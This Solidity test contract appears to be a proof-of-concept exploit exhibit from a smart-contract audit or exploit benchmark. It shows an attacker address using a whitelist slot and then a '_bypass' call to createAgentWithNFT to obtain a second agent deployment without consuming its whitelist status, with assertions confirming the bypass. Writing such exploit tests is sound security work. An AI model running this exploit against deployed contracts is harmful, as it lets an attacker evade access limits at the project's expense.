// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L00_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker;

    function exploit() internal override {
        _impact("token_decimals", 18);
        attacker = vm.addr(0xA11CE);
        nft = new MockERC721();

        _setupWhitelistAndNFT();
        _firstWhitelistAgent();
        _secondAgentViaNFTBypass();
    }

    function _setupWhitelistAndNFT() private {
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function _firstWhitelistAgent() private {
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)),
            "proposal-one",
            address(0),
            "https://app.crestal.network",
            1
        );

        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 2, "whitelist not Pickup");
    }

    function _secondAgentViaNFTBypass() private {
        bytes32 projectId2 = bytes32(uint256(2));
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            projectId2,
            "proposal-two",
            address(0),
            "https://app.crestal.network",
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistSecondAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 2, "whitelist status changed");
        assertEq(uint256(uint8(blueprint.nftTokenIdMap(2))), 2, "second NFT not consumed");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no second request");

        (,, bytes32[] memory reqs) = blueprint.getProjectInfo(projectId2);
        assertGt(reqs.length, 0, "second project not created");
    }
}
